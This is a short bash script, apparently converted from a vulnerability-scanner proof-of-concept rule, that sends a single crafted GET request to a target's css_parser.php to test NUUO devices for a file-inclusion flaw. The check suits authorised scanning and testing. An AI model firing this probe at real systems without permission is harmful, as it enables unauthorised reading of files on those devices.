#!/bin/bash
# Converted from pocs\nuuo-file-inclusion.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/css_parser.php?css=css_parser.php"
